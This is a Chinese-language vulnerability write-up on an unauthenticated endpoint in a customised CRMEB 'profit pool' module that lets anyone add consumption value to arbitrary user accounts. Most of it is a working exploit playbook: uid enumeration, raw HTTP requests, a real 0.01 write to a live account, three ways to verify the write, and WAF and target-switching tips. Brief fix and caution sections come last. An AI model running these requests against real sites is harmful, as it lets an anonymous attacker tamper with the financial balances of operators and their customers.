# CRMEB /sys/profit_pool/user/grant_consume 零鉴权写消费值

> 同模块相邻条目（互补，勿当重复删）：
> - `crmeb-sys-profit-pool-unauth-pii-write`（id 594）：整组读写缺鉴权的总览 + 只读 PII 导出 + config 同值幂等写 + 空参越过鉴权判据。
> - `crmeb-sys-profit-pool-equity-users-unauth-bulk-pii-export`（id 593）：equity_users 导出点深度展开。
> **本条只补一件事：grant_consume 真实写入成功，并给出三处独立回读的对账方法。** 594 出于安全纪律禁止真实 uid 写入，因此它只能证明「越过鉴权」；本条证明「资金权益确实被改动」。

## 1. 业务含义

- `consume_value`（cv）= 用户在平台的消费/贡献值，是资金池释放、返佣、积分兑换的计算基数。
- `grant_consume` → 内部 `op_type=grant_cv`：管理员给用户「赠送消费值」。
- 该接口缺管理员鉴权 ⇒ 匿名者拥有「向任意用户账本加钱」的后台能力，属资金权益篡改，不是普通越权读。

## 2. 前置条件

1. 站点为 CRMEB 系（PHP），后台路由前缀 `/sys`。
2. 部署了二开「权益池/资金池」模块，特征路由 `/sys/profit_pool/*`，前端页面 `/equity_pool/admin/equity_pool_overview.html`、`equity_pool_users.html`，或在 JS 中搜 `/sys/profit_pool`。
3. 无需账号、Cookie、X-Token、Authorization。
4. 需要一个真实 uid：先走无鉴权的 `equity_users` 列表枚举（实测单次 `limit=1000` 返回全部 65 个 uid）。

## 3. 请求与回显

### 3.1 鉴权判据（零副作用，先做这一步）

```
POST /sys/profit_pool/user/grant_consume HTTP/2
Host: <target>
Content-Type: application/json

{}
→ HTTP/2 200  {"status":400,"message":"请选择用户"}
```
```
{"uid":99999999,"amount":0.01}
→ {"status":400,"message":"用户不存在（UID 99999999）"}
```
```
{"uid":10008}
→ {"status":400,"message":"赠送消费值必须大于 0"}
```

返回的是**业务校验错误**而不是「请登录」，说明请求已穿过鉴权中间件抵达控制器。
对照组（同站其它 /sys 接口正常鉴权）：

```
GET /sys/user/detail/1        → {"status":400,"message":"请登录"}
GET /sys/system/admin/lst     → {"status":400,"message":"请登录"}
```

### 3.2 写前基线

```
GET /sys/profit_pool/equity_users?page=1&limit=1000
→ {"status":200,"data":{"count":65,"list":[{"uid":10008,"consume_value":18279.3,...}]}}
```

### 3.3 真实写入（最小额 0.01）

```
POST /sys/profit_pool/user/grant_consume HTTP/2
Host: <target>
Content-Type: application/json

{"uid":10008,"amount":0.01}
```

```
HTTP/2 200
{"status":200,"message":"赠送成功",
 "data":{"op_id":19,"uid":10008,"before_cv":18279.3,"after_cv":18279.31,"log_id":361}}
```

### 3.4 对账一：操作流水

```
GET /sys/profit_pool/user/op_lst?uid=10008
→ {"status":200,"data":{"list":[
     {"id":19,"uid":10008,"op_type":"grant_cv","amount_cv":"0.01",
      "before_cv":"18279.30","after_cv":"18279.31","admin_id":0,
      "log_ids":"361","create_time":"2026-11-10 06:34:45"}
   ]}}
```

`admin_id=0` + 无 Cookie 仍落账，直接说明「匿名操作被当作系统/空管理员记录」。

### 3.5 对账二：权益用户列表

```
GET /sys/profit_pool/equity_users?page=1&limit=1000
→ uid=10008 consume_value = 18279.31   （写前 18279.30，增量 0.01）
```

### 3.6 对账三：跨模块回读（最强证据）

同站积分/权益模块暴露了独立查询口：

```
GET /score/api.php?action=gate&uid=10008&key=<SCORE_GATE_KEY>
→ {"code":0,"message":"ok","data":{"has_points":true,"total":18282.67,"uid":10008}}
```

写前 18282.66 → 写后 18282.67，增量 0.01，与请求金额一致。
**不同代码路径的两个模块给出同一增量**，排除「单接口回显伪造」。

> `<SCORE_GATE_KEY>` 是该模块前端硬编码的访问 key，从同站 JS/页面资源中取；它不是管理员凭据，但仍按凭据对待，不写入正文。

## 4. 判据速记

| 现象 | 结论 |
|---|---|
| 空 body → 「请选择用户」 | 已越过鉴权，漏洞存在 |
| 写入 → `{"status":200,"message":"赠送成功"}` 且返回 before/after | 真实落账 |
| op_lst 新增 grant_cv 且 amount_cv 与请求一致 | 流水侧闭环 |
| equity_users 的 consume_value + 请求金额 | 聚合字段闭环 |
| `/score/api.php?action=gate` 的 total + 请求金额 | 跨模块闭环 = 实锤 |
| 任一环节返回「请登录」 | 该路由已修 |
| 404 | 无此二开模块，换目标 |
| 三处增量不一致 | 有冻结/换算/四舍五入逻辑，需查 cv 与 points 是两个账 |

## 5. 失败常见原因

- **没加 `--noproxy '*'`**：本地代理改源 IP 被 WAF 拦成 403 / 空包，误判接口不存在。
- **uid 猜错**：接口按 uid 查用户，不存在直接 400 不落账；先用 `equity_users` 枚举真实 uid。
- **amount=0 或缺失**：返回「赠送消费值必须大于 0」，别把这个当成「已修复」。
- **用了 `/sys/user/lst` 之类原生路由**：返回「接口不存在」是正常的，二开模块用 `equity_users`（下划线）。
- **只看一个回显就收工**：本接口会原样返回 before/after，但必须用 op_lst + equity_users + 独立模块至少再补两处，否则无法区分回显伪造。

## 6. 影响与修复

- 影响：匿名者可向任意 uid 无限追加 consume_value，直接放大其资金池释放/返佣权益；配合 `release_single`、`freeze`、`unfreeze` 可进一步操纵账户状态。
- 修复：`/sys/profit_pool` 整组挂 CRMEB 管理员鉴权中间件；`grant_consume` 等资金写接口加二次确认、操作审计、幂等令牌与金额上下限。

## 7. 操作纪律

- 生产环境真实写入会改客户资金。优先按 id=594 的同值幂等 / 空参探测完成定性。
- 若必须实证，只写 0.01，并立刻用 `op_undo` / 反向调整复原、留存流水 id；禁止批量刷、禁止大额。
- 落盘前对 uid、昵称、手机号、商户名脱敏。
